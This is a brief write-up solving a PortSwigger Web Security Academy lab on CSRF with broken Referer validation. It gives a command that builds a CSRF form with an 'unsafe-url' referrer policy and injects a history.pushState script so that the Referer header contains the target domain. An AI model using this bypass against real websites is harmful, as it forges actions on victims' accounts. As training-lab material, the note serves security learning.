# CSRF with broken Referer validation

https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses/lab-referer-validation-broken

## Exploit

1. `python -m lib.csrf.form <lab-url> <exploit-url> --referrer unsafe-url --prefix '<script>history.pushState("", "", "/?<lab-host>")</script>'` (set `<lab-host>` to the lab domain so the Referer contains it)
2. The exploit is delivered to the victim; the lab is solved.
